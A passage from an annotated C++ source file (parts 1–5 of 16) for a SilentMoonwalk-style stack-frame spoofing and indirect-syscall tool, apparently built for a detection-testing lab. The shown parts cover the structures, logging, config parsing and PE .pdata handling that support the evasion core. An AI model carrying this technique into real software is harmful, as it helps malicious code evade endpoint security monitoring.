本段定义编译前提宏、包含 Win32/C++ 头文件，补齐 2 字节 `UwCode` 与 4 字节头 `UwInfo` 并做编译期尺寸断言；`SwitchCtx` 是 C++ 与运行时机器码跳板共享的唯一参数块（含保存的 `SavedRsp`/`SavedRbp`、间接 syscall 参数、网关与 gadget 地址、VEH 状态与 `RetLen`/`InfoBuf` 输出区），所有字段偏移经 `offsetof` 在发射段引用。`FnUnwind` 按 x64 文档固定为 7 参数（`HandlerData` 在 x64 不存在），运行时从 ntdll 解析避免头文件差异。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 1/16 段：文件头、展开结构、SwitchCtx 共享块与全局声明
// 仅用于自有隔离靶场进程：组合 SilentMoonwalk 风格合成帧与 210/211 间接系统调用，观察检测遥测。
// 输入：D02 四层配置（5 个占位符）与 --pivot/--alloc-stack/--selftest/--help；不联网、不跨进程。
// 依赖：MSVC 19.3x x64、Windows SDK 10.0.22621、kernel32.lib；ntdll 导出运行时 GetProcAddress 解析。
#if !defined(_M_X64)
#error "SilentMoonwalk栈帧构造.cpp 仅支持 MSVC x64 原生编译"
#endif
#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <exception>
#include <map>
#include <string>
#include <type_traits>
#include <utility>
#include <vector>
namespace {
using FnLookup = PRUNTIME_FUNCTION (NTAPI*)(DWORD64, PDWORD64, PDWORD);  // RtlLookupFunctionEntry
using FnUnwind = PVOID (NTAPI*)(DWORD, DWORD64, DWORD64, PRUNTIME_FUNCTION,
                                PCONTEXT, PDWORD64, PDWORD64);         // RtlVirtualUnwind（x64 7 参）
using FnCapture = VOID (NTAPI*)(PCONTEXT);                             // RtlCaptureContext
using FnRestoreContext = VOID (NTAPI*)(PCONTEXT, PEXCEPTION_RECORD);   // RtlRestoreContext
using FnPivotEntry = uint64_t (NTAPI*)(void);                          // 跳板统一无参入口，NTSTATUS 从 RAX 返回
FnLookup g_pfnLookup = nullptr;
FnUnwind g_pfnUnwind = nullptr;
FnCapture g_pfnCapture = nullptr;
FnRestoreContext g_pfnRestoreCtx = nullptr;
constexpr size_t kMaxCfgBytes = 1048576;  // D02 配置上限 1 MiB
constexpr int kMaxStackDepth = 16;        // 最大伪造帧层数上限，防合成栈过度膨胀
// x64 UNWIND_CODE 操作码常量（Common.h / PE 规范），只列本卡模型需要区分的值
constexpr uint8_t kUwPushNonVol = 0, kUwAllocLarge = 1, kUwAllocSmall = 2, kUwSetFpReg = 3;
constexpr uint8_t kUwSaveNonVol = 4, kUwSaveNonVolBig = 5, kUwEpilog = 6;
constexpr uint8_t kUwSaveXmm128 = 8, kUwSaveXmm128Big = 9, kUwPushMachFrame = 10;
constexpr uint8_t kUnwFlagChainInfo = 0x04;  // Flags bit2：链式展开信息，本卡候选筛选保守拒绝
#pragma pack(push, 1)
struct UwCode { uint8_t CodeOffset; uint8_t UnwindOp : 4; uint8_t OpInfo : 4; };  // 2 字节展开码槽
struct UwInfo {  // UNWIND_INFO 头 4 字节 + 变长 Codes；Codes 以 2 字节 slot 计 CountOfCodes
    uint8_t Version : 3; uint8_t Flags : 5;
    uint8_t SizeOfProlog; uint8_t CountOfCodes;
    uint8_t FrameRegister : 4; uint8_t FrameOffset : 4;
    UwCode Codes[1];
};
#pragma pack(pop)
static_assert(sizeof(UwCode) == 2 && offsetof(UwInfo, Codes) == 4, "x64 UNWIND 布局固定");
// SwitchCtx：跳板通过 movabs r11, &g_ctx 取地址，字段全部用 offsetof 发射，禁止手抄偏移。
struct alignas(16) SwitchCtx {
    uint64_t SavedRsp, SavedRbp, InitRbp, Ssn, GateAddr, ExecStubAddr;
    uint64_t PopRspGadget, AddRspGadget, PivotArg, RestoreAddr, RtlRestoreAddr, RestoreCtxPtr;
    uint64_t Mode;          // 0=poprsp，1=addsp，2=rtlrestore（仅日志核对用，跳转路径在生成期固化）
    uint64_t Args[4];       // 前 4 个寄存器参数槽，未用槽保持 0
    uint64_t InWindow, VehCount, VehCode;  // VEH 只写计数与异常码，不在异常栈内做格式化输出
    uint64_t RetLen;        // NtQueryInformationProcess 第 5 参数（栈参数）指向的输出
    uint64_t InfoBuf[8];    // 64 字节缓冲，容纳 48 字节 PROCESS_BASIC_INFORMATION（前 8 字节为 Peb 偏移区）
};
static_assert(std::is_standard_layout<SwitchCtx>::value, "SwitchCtx 须为标准布局供 offsetof");
// ProcBasicInfo 只取本卡断言用字段偏移：+0x08 PebBaseAddress、总长 48 字节（与 x64 ABI 一致）。
struct alignas(8) ProcBasicInfo {
    int32_t ExitStatus; uint32_t Pad0; uint64_t PebBaseAddress; uint64_t AffinityMask;
    int32_t BasePriority; uint32_t Pad1; uint64_t UniqueProcessId; uint64_t InheritedPid;
};
static_assert(sizeof(ProcBasicInfo) == 48 && offsetof(ProcBasicInfo, PebBaseAddress) == 8,
              "PROCESS_BASIC_INFORMATION x64 布局校验");
SwitchCtx g_ctx{};        // 全局共享块：放在 EXE 数据段，跳板以 64 位绝对地址寻址
CONTEXT g_restoreCtx{};   // rtlrestore 模式使用的 CONTEXT 快照
struct CardError : std::exception {  // 受控错误：携带 D02 退出码 0–4 与 E_* 短码，在 main 统一记 fatal
    int code; const char* shortCode; std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
struct Config {  // 合并后的运行配置；只存占位符对应值与命令行专有开关
    std::string configPath, logLevel = "INFO", targetFunc, fakeFuncs, pivot = "poprsp";
    int depth = 2;
    bool explicitConfig = false, selftest = false, help = false, allocStack = false;
};
Config g_cfg;
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```
条件：见卡头前提；本段另需 MSVC 19.3x x64 编译（`_M_X64` 且非 WOW64，运行期在 `run` 再复核）与 SDK 10.0.22621 头文件；位域布局依赖 MSVC 小端位域分配规则（与 PE x64 `UNWIND_CODE`/`UNWIND_INFO` 字节序一致）。
检测/噪声：无独立行为，随主流程（配置合并、`.pdata` 解析与跳板生成）触发；本段只有类型、静态断言与全局存储声明，不产生文件、网络、内存保护或进程事件。

### 2. JSON Lines 日志、字符串转义与数值辅助

`levelOf`/`jsonEscape`/`utcNow`/`emitLog` 输出符合 D02 第 4 节的单行 JSON 日志到 `stderr`，`msg`/`err` 截断至 256 字符并转义控制字符，写失败不改变程序退出码。`toWide`/`winErr`/`parseDecU64`/`fmtHex` 提供路径宽字符转换、固定英文数字错误描述、防溢出十进制解析与十六进制日志文本格式化；日志文本只放偏移与状态，不放绝对地址。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 2/16 段：JSON Lines 日志、字符串转义与数值辅助
int levelOf(const std::string& s) {  // 级别名转阈值 0..3；非法返回 -1
    if (s == "DEBUG") return 0; if (s == "INFO") return 1;
    if (s == "WARN") return 2;  if (s == "ERROR") return 3;
    return -1;
}
std::string jsonEscape(const std::string& s) {  // RFC 8259 字符串体转义，不含外层双引号
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);  // UTF-8 多字节原样保留
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", static_cast<unsigned>(c)); out += b; }
    }
    return out;
}
std::string utcNow() {  // 生成带 Z 的 UTC 毫秒时间戳
    FILETIME ft{}; GetSystemTimeAsFileTime(&ft);  // FILETIME 为 1601 年起 100ns 间隔，换算 Unix 毫秒精确到毫秒
    uint64_t t100 = (static_cast<uint64_t>(ft.dwHighDateTime) << 32) | ft.dwLowDateTime;
    long long ms = static_cast<long long>(t100 / 10000ULL - 11644473600000ULL);
    std::time_t sec = static_cast<std::time_t>(ms / 1000); std::tm tm{}; gmtime_s(&tm, &sec);
    char buf[40]; std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
        tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec, ms % 1000);
    return buf;
}
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr, long long bytes = -1) {
    if (lvl < g_logLevel) return;  // 低于阈值直接丢弃，不消耗格式化时间
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"smwframe\",\"event\":\"" + jsonEscape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (err && *err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);  // bytes 仅在非负时输出
    std::fprintf(stderr, "%s\n", (line + "}").c_str()); std::fflush(stderr);  // 写失败不改退出码
}
std::wstring toWide(const std::string& s) {  // 系统 ANSI 代码页转 UTF-16；失败返回空串
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    if (!MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), &w[0], n)) return {};
    return w;
}
std::string winErr(DWORD e) {  // 固定格式 Win32 错误码，避免 FormatMessage 本地化文本差异
    return "Win32 error " + std::to_string(static_cast<unsigned long>(e));
}
bool parseDecU64(const std::string& s, uint64_t& out) {  // 严格十进制解析并防 uint64 溢出
    if (s.empty()) return false; uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;  // 拒绝正负号、空格与 0x 前缀
        uint64_t d = static_cast<uint64_t>(c - '0');
        if (v > (UINT64_MAX - d) / 10) return false; v = v * 10 + d;
    }
    out = v; return true;
}
std::string fmtHex(uint64_t v) { char b[24]; std::snprintf(b, sizeof(b), "0x%llx", static_cast<unsigned long long>(v)); return b; }
```
条件：见卡头前提；`emitLog` 在跳板窗口外调用，不在 VEH 或 `PivotStub`/`RestoreStub` 内执行；`MultiByteToWideChar` 只转换配置/参数中的模块与路径文本。
检测/噪声：无独立系统行为，随各阶段主流程触发；日志写 `stderr`（若调用方重定向到文件则产生该文件的创建/写入审计），内容不含绝对地址与配置原文。

### 3. 扁平 JSON 解析、UTF-8 校验与配置文件读取

本段实现扁平 JSON 解析器 `JParser`（仅接受顶层 `{...}` 对象、字符串/十进制整数/布尔/null 标量值，拒绝嵌套结构、重复键与尾随内容）以及基于 `MultiByteToWideChar(MB_ERR_INVALID_CHARS)` 的严格 UTF-8 与内嵌 NUL 校验。`readJsonLayer` 负责配置文件打开与 1 MiB 上限读取：显式指定路径不存在抛 `E_ARG(1)`，访问被拒抛 `E_PERM(4)`，默认路径缺失跳过文件层并返回 `loaded=false`。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 3/16 段：扁平 JSON 解析、UTF-8 校验与配置文件读取
struct JVal { int kind = 0; std::string s; };  // kind: 1=string, 2=整数数字文本, 3=bool/null 字面量
struct JParser {  // 单遍游标解析；s 为完整配置文本引用，kv 保存顶层键值
    const std::string& s; size_t p = 0; std::map<std::string, JVal> kv;
    explicit JParser(const std::string& text) : s(text) {}
    void ws() { while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p; }
    bool hex4(unsigned& cp) {  // 读取 4 位十六进制 Unicode 码元
        if (p + 4 > s.size()) return false; cp = 0;
        for (int i = 0; i < 4; ++i) {
            char c = s[p++]; int d = (c >= '0' && c <= '9') ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false; cp = (cp << 4) | static_cast<unsigned>(d);
        }
        return true;
    }
    bool str(std::string& out) {  // 解析双引号字符串及常用转义（不支持跨段代理对，遇代理区直接拒绝）
        if (p >= s.size() || s[p++] != '"') return false; out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]); if (c == '"') return true;
            if (c < 0x20) return false;  // 未转义控制字符非法
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false; char e = s[p++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'n') out += '\n'; else if (e == 'r') out += '\r'; else if (e == 't') out += '\t';
            else if (e == 'b') out += '\b'; else if (e == 'f') out += '\f';
            else if (e == 'u') { unsigned cp = 0; if (!hex4(cp) || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
                char b[4]; int n = cp < 0x80 ? 1 : cp < 0x800 ? 2 : 3;
                if (n == 3) { b[0] = static_cast<char>(0xE0 | (cp >> 12)); b[1] = static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); b[2] = static_cast<char>(0x80 | (cp & 0x3F)); }
                else if (n == 2) { b[0] = static_cast<char>(0xC0 | (cp >> 6)); b[1] = static_cast<char>(0x80 | (cp & 0x3F)); }
                else b[0] = static_cast<char>(cp); out.append(b, static_cast<size_t>(n)); }
            else return false;  // 未知转义拒绝
        }
        return false;
    }
    bool parse() {  // 顶层对象入口：解析结束后游标须位于末尾，防尾随内容
        ws(); if (p >= s.size() || s[p++] != '{') return false; ws();
        if (p < s.size() && s[p] == '}') { ++p; ws(); return p == s.size(); }
        for (;;) {
            ws(); std::string k, val; JVal v;
            if (!str(k) || kv.count(k)) return false;  // 重复键判 E_JSON
            ws(); if (p >= s.size() || s[p++] != ':') return false; ws();
            if (p < s.size() && s[p] == '"') { if (!str(val)) return false; v.kind = 1; v.s = val; }
            else if (p < s.size() && (s[p] == '-' || std::isdigit(static_cast<unsigned char>(s[p])))) {
                size_t st = p; if (s[p] == '-') ++p; size_t d0 = p;
                while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
                if (p == d0 || (s[d0] == '0' && p - d0 > 1)) return false;  // 禁前导零
                v.kind = 2; v.s = s.substr(st, p - st);
            } else if (s.compare(p, 4, "true") == 0) { p += 4; v.kind = 3; v.s = "true"; }
            else if (s.compare(p, 5, "false") == 0) { p += 5; v.kind = 3; v.s = "false"; }
            else if (s.compare(p, 4, "null") == 0) { p += 4; v.kind = 3; v.s = "null"; }
            else return false;  // 嵌套对象/数组/小数指数值均不在扁平配置子集内
            kv[k] = v; ws(); if (p >= s.size()) return false;
            if (s[p] == ',') { ++p; continue; } if (s[p] == '}') { ++p; ws(); return p == s.size(); }
            return false;
        }
    }
};
bool validUtf8Text(const std::string& s) {  // 拒绝 BOM、内嵌 NUL 与非 UTF-8 字节序列
    if (s.empty() || s.find('\0') != std::string::npos) return false;
    if (s.size() >= 3 && static_cast<unsigned char>(s[0]) == 0xEF &&
        static_cast<unsigned char>(s[1]) == 0xBB && static_cast<unsigned char>(s[2]) == 0xBF) return false;
    return s.size() <= 0x7FFFFFFF &&
        MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0) > 0;
}
bool readJsonLayer(const std::string& path, bool explicitCfg, std::map<std::string, JVal>& kv, bool& loaded) {
    loaded = false; std::wstring wp = toWide(path); if (wp.empty()) throw CardError(1, "E_ARG", "config path encoding failed");
    HANDLE h = CreateFileW(wp.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit --config not found");
            emitLog(2, "WARN", "config.default_missing", 1, "default config missing; defaults used"); return false;
        }
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read access denied");
        throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    }
    std::string text; char buf[8192]; DWORD got = 0; bool ok = true;
    for (;;) { if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) { ok = false; break; }
        if (got == 0) break; text.append(buf, got);
        if (text.size() > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); } }
    DWORD readErr = GetLastError(); CloseHandle(h);  // 关闭句柄后再按错误抛出
    if (!ok) throw CardError(readErr == ERROR_ACCESS_DENIED ? 4 : 2, readErr == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "config read failed: " + winErr(readErr));
    if (!validUtf8Text(text)) throw CardError(3, "E_JSON", "config not valid UTF-8 or has BOM/NUL");
    JParser jp(text); if (!jp.parse()) throw CardError(3, "E_JSON", "flat JSON syntax/type structure invalid");
    kv.swap(jp.kv); loaded = true; return true;
}
```
条件：见卡头前提；配置文件须为扁平 UTF-8 JSON 对象（不含注释、尾随逗号与嵌套结构），单文件不超过 1 MiB。
检测/噪声：`CreateFileW`/`ReadFile` 读取配置会产生普通本地文件读取事件（EDR/审计文件读可见，Sysmon 11 仅针对新建文件，本卡只读不新建配置）；JSON 校验失败在写日志后退出 3（`E_JSON`），错误文本不回显配置值。

### 4. 命令行解析、四层配置合并与取值校验

`splitFrameList` 校验并拆分 `<FAKE_FRAME_FUNCS>`（逗号分隔 `模块.dll!函数名`，禁路径分隔符与 `..` 段，杜绝从工作目录加载任意 DLL）。`loadConfig` 依次解析命令行（优先级最高且锁定对应字段）、读取 JSON 文件层，再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译宏」合并 5 个占位符并做类型/范围/白名单校验，最后设置日志阈值并输出 `config.loaded`。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 4/16 段：命令行解析、四层配置合并与取值校验
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_TARGET_NT_FUNCTION_DEFAULT
#define CSKF_TARGET_NT_FUNCTION_DEFAULT "NtQueryInformationProcess"
#endif
#ifndef CSKF_FAKE_FRAME_FUNCS_DEFAULT
#define CSKF_FAKE_FRAME_FUNCS_DEFAULT "kernel32.dll!BaseThreadInitThunk,ntdll.dll!RtlUserThreadStart"
#endif
#ifndef CSKF_STACK_SPOOF_DEPTH_DEFAULT
#define CSKF_STACK_SPOOF_DEPTH_DEFAULT 2
#endif
bool identOk(const std::string& s, size_t maxLen) {  // 标识符字符集 [A-Za-z0-9_] 校验
    if (s.empty() || s.size() > maxLen) return false;
    for (char c : s) if (!(std::isalnum(static_cast<unsigned char>(c)) || c == '_')) return false;
    return true;
}
bool splitFrameList(const std::string& raw, std::vector<std::pair<std::string, std::string>>& out) {
    out.clear(); size_t pos = 0;
    for (;;) { size_t comma = raw.find(',', pos); std::string item = raw.substr(pos, comma == std::string::npos ? std::string::npos : comma - pos);
        while (!item.empty() && std::isspace(static_cast<unsigned char>(item.front()))) item.erase(item.begin());
        while (!item.empty() && std::isspace(static_cast<unsigned char>(item.back()))) item.pop_back();
        size_t bang = item.find('!'); std::string mod = bang == std::string::npos ? "" : item.substr(0, bang);
        std::string fn = bang == std::string::npos ? "" : item.substr(bang + 1);
        std::string stem = mod; for (char& c : stem) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
        if (stem.size() < 5 || stem.compare(stem.size() - 4, 4, ".dll") != 0 ||
            !identOk(stem.substr(0, stem.size() - 4), 64) || !identOk(fn, 128)) return false;
        if (item.find('!') != item.rfind('!')) return false;  // 只允许一个 '!'
        out.emplace_back(stem, fn); if (comma == std::string::npos) break; pos = comma + 1;
    }
    return out.size() >= 2 && out.size() <= 16;  // 最少内外两层帧，最多 16 层
}
std::string envOr(const char* key, const std::string& fallback) {  // 环境变量非空才覆盖下层值
    const char* v = std::getenv(key); return (v && *v) ? v : fallback;
}
void loadConfig(int argc, char** argv) {
    struct CliVal { std::string s; bool set = false; };
    CliVal cLog, cTgt, cFake, cDepth; std::string cfgPath = CSKF_CONFIG_DEFAULT; bool explicitCfg = false;
    for (int i = 1; i < argc; ++i) { std::string a = argv[i];
        auto need = [&]() -> std::string { if (i + 1 >= argc) throw CardError(1, "E_ARG", "missing value for " + a); return argv[++i]; };
        if (a == "--help") { g_cfg.help = true; return; }
        if (a == "--selftest") { g_cfg.selftest = true; continue; }
        if (a == "--alloc-stack") { g_cfg.allocStack = true; continue; }
        if (a == "--pivot") { g_cfg.pivot = need(); continue; }
        if (a == "--config") { cfgPath = need(); explicitCfg = true; continue; }
        if (a == "--log-level") { cLog = {need(), true}; continue; }
        if (a == "--target-function") { cTgt = {need(), true}; continue; }
        if (a == "--fake-funcs") { cFake = {need(), true}; continue; }
        if (a == "--depth") { cDepth = {need(), true}; continue; }
        throw CardError(1, "E_ARG", "unknown argument: " + a);
    }
    if (!explicitCfg) { std::string ec = envOr("CSKF_CONFIG", ""); if (!ec.empty()) { cfgPath = ec; explicitCfg = true; } }
    if (cfgPath.empty() || cfgPath.size() > 260) throw CardError(1, "E_ARG", "config path length invalid");
    std::map<std::string, JVal> js; bool loaded = false; readJsonLayer(cfgPath, explicitCfg, js, loaded);
    auto pickStr = [&](const char* key, const CliVal& cli, const char* envName, const std::string& def) -> std::string {
        if (cli.set) return cli.s; std::string e = envOr(envName, ""); if (!e.empty()) return e;
        auto it = js.find(key); if (it != js.end()) { if (it->second.kind != 1) throw CardError(3, "E_VERIFY", std::string(key) + " must be JSON string"); return it->second.s; }
        return def;
    };
    g_cfg.configPath = cfgPath; g_cfg.logLevel = pickStr("log_level", cLog, "CSKF_LOG_LEVEL", CSKF_LOG_LEVEL_DEFAULT);
    g_cfg.targetFunc = pickStr("target_nt_function", cTgt, "CSKF_TARGET_NT_FUNCTION", CSKF_TARGET_NT_FUNCTION_DEFAULT);
    g_cfg.fakeFuncs = pickStr("fake_frame_funcs", cFake, "CSKF_FAKE_FRAME_FUNCS", CSKF_FAKE_FRAME_FUNCS_DEFAULT);
    std::string depthStr;  // depth 支持 JSON 数字或字符串环境变量，但类型不符必须按 E_VERIFY 拒绝
    if (cDepth.set) depthStr = cDepth.s;
    else { std::string ed = envOr("CSKF_STACK_SPOOF_DEPTH", ""); if (!ed.empty()) depthStr = ed;
        else { auto it = js.find("stack_spoof_depth"); if (it != js.end()) { if (it->second.kind != 2 || it->second.s[0] == '-') throw CardError(3, "E_VERIFY", "stack_spoof_depth must be non-negative JSON integer"); depthStr = it->second.s; }
            else depthStr = std::to_string(CSKF_STACK_SPOOF_DEPTH_DEFAULT); } }
    uint64_t d = 0; if (!parseDecU64(depthStr, d)) throw CardError(3, "E_VERIFY", "depth is not a decimal integer");
    g_cfg.depth = static_cast<int>(d); std::vector<std::pair<std::string, std::string>> fl;
    if (g_cfg.logLevel.empty() || levelOf(g_cfg.logLevel) < 0) throw CardError(1, "E_ARG", "log_level not in DEBUG/INFO/WARN/ERROR");
    g_logLevel = levelOf(g_cfg.logLevel);  // 校验通过后才更新日志阈值
    if (g_cfg.targetFunc != "NtQueryInformationProcess" && g_cfg.targetFunc != "NtClose") throw CardError(1, "E_ARG", "target_nt_function not in safe whitelist");
    if (!splitFrameList(g_cfg.fakeFuncs, fl)) throw CardError(1, "E_ARG", "fake_frame_funcs format/count invalid");
    if (d < 1 || d > static_cast<uint64_t>(kMaxStackDepth) || d > fl.size()) throw CardError(1, "E_ARG", "stack_spoof_depth out of range or exceeds frame list");
    if (g_cfg.pivot != "poprsp" && g_cfg.pivot != "addsp" && g_cfg.pivot != "rtlrestore") throw CardError(1, "E_ARG", "pivot must be poprsp/addsp/rtlrestore");
    int unknown = 0; for (const auto& kv : js) if (kv.first != "log_level" && kv.first != "target_nt_function" &&
        kv.first != "fake_frame_funcs" && kv.first != "stack_spoof_depth") ++unknown;
    if (unknown > 0) emitLog(2, "WARN", "config.unknown", 0, "unknown config keys ignored: count=" + std::to_string(unknown));
    emitLog(1, "INFO", "config.loaded", 0, "config loaded: target=" + g_cfg.targetFunc + " depth=" +
        std::to_string(g_cfg.depth) + " frames=" + std::to_string(fl.size()) + " pivot=" + g_cfg.pivot +
        " log_level=" + g_cfg.logLevel + " selftest=" + (g_cfg.selftest ? "1" : "0"), nullptr, -1);
    (void)loaded;
}
```
条件：见卡头前提；`CSKF_STACK_SPOOF_DEPTH` 与 `<STACK_SPOOF_DEPTH>` 编译宏按 D02 无符号整数口径传入（环境变量负号与非十进制归 `E_VERIFY(3)`，`--depth` 文本非十进制同样先报解析失败归 `E_VERIFY`，超范围归 `E_ARG(1)`）；`splitFrameList` 把模块名统一转小写并强制 `.dll` 后缀与 `[A-Za-z0-9_]` 词干。
检测/噪声：`loadConfig` 只读环境变量、命令行与配置文件并写 `stderr` 日志；不写注册表、不改环境变量、不触碰目标线程栈。未知键告警只输出计数，不泄露误放入 JSON 的敏感字段名或值。

### 5. PE `.pdata` 定位、System32 路径校验与 SEH 安全展开

本段把模块异常目录解析为 `RUNTIME_FUNCTION` 数组视图 `ModView`，强制 `Machine == AMD64`、`Magic == 0x20B`、`DataDirectory[3]` 字节数为 12 的倍数且不越出 `SizeOfImage`；`startsWithSys32` 保证帧函数模块物理位于系统目录根下而非当前目录或子目录。`safeUnwind` 用纯 POD 局部变量包裹 `RtlVirtualUnwind`（x64 7 参数，`HandlerType = UNW_FLAG_NHANDLER`），避免 `/EHsc` 下 C2712 并捕获展开中偶发内存访问异常。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 5/16 段：PE .pdata 定位、System32 路径校验与 SEH 安全展开
static_assert(sizeof(RUNTIME_FUNCTION) == 12, "RUNTIME_FUNCTION 必须为 12 字节");
struct ModView {  // 模块 .pdata 只读视图：指针在模块保持加载期间有效，不做 FreeLibrary
    HMODULE h = nullptr; uint64_t base = 0; uint32_t size = 0;
    const RUNTIME_FUNCTION* rf = nullptr; size_t rfCount = 0; std::string label;
};
bool startsWithSys32(const std::wstring& path, std::wstring& fname) {  // 校验路径直接位于 %SystemRoot%\System32 下
    wchar_t sys[MAX_PATH]{}; UINT n = GetSystemDirectoryW(sys, MAX_PATH);
    if (!n || n >= MAX_PATH) return false;  // 系统目录查询失败时保守拒绝
    std::wstring root(sys, n); const wchar_t sep = static_cast<wchar_t>(92); root += sep;
    if (path.size() <= root.size()) return false;  // 路径须比根目录长才有文件名
    for (size_t i = 0; i < root.size(); ++i) {  // ASCII 大小写无关比较系统目录前缀
        wchar_t a = path[i], b = root[i];
        if (a >= L'A' && a <= L'Z') a = static_cast<wchar_t>(a - L'A' + L'a');
        if (b >= L'A' && b <= L'Z') b = static_cast<wchar_t>(b - L'A' + L'a');
        if (a != b) return false;
    }
    fname = path.substr(root.size());  // 不允许子目录分隔符或正斜杠绕过 System32 根目录约束
    return !fname.empty() && fname.find(sep) == std::wstring::npos && fname.find(L'/') == std::wstring::npos;
}
bool initModView(HMODULE h, const std::string& label, ModView& out) {  // 解析并校验模块 .pdata
    if (!h) throw CardError(3, "E_VERIFY", "null module handle for " + label);
    uint64_t base = reinterpret_cast<uint64_t>(h);  // HMODULE 即映像加载基址
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 || dos->e_lfanew >= 0x1000000) {
        emitLog(2, "WARN", "frame.reject", 3, "DOS header invalid: " + label); throw CardError(3, "E_VERIFY", "bad DOS header");
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        emitLog(2, "WARN", "frame.reject", 3, "not native AMD64 PE: " + label); throw CardError(3, "E_VERIFY", "arch mismatch");
    }
    uint32_t sz = nt->OptionalHeader.SizeOfImage;  // 先取映像尺寸，再核对各表范围不越界
    const auto& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_EXCEPTION || sz < 0x1000 ||
        static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > sz ||
        dd.VirtualAddress == 0 || dd.Size == 0 || dd.Size % sizeof(RUNTIME_FUNCTION) != 0 ||
        static_cast<uint64_t>(dd.VirtualAddress) + dd.Size > sz) {
        emitLog(2, "WARN", "frame.reject", 3, "exception dir missing or size%12!=0: " + label);
        throw CardError(3, "E_VERIFY", ".pdata size or bounds invalid for " + label);
    }
    out.h = h; out.base = base; out.size = sz; out.label = label;  // 填装视图并记录结构计数日志
    out.rf = reinterpret_cast<const RUNTIME_FUNCTION*>(base + dd.VirtualAddress);
    out.rfCount = dd.Size / sizeof(RUNTIME_FUNCTION);
    emitLog(1, "INFO", "pdata.parsed", 0, "exception directory ok: module=" + label +
        " entries=" + std::to_string(out.rfCount) + " size_multiple_of_12=1");
    return true;
}
const ModView& loadModuleView(const std::string& modLower) {  // 仅从 System32 加载/取得模块并缓存视图
    static std::map<std::string, ModView> cache;  // 进程生命周期内缓存，保证 rf 指针不随卸载失效
    auto it = cache.find(modLower); if (it != cache.end()) return it->second;
    std::wstring w = toWide(modLower); HMODULE h = GetModuleHandleW(w.c_str());
    if (!h) h = LoadLibraryExW(w.c_str(), nullptr, LOAD_LIBRARY_SEARCH_SYSTEM32);  // 只按 System32 搜索加载
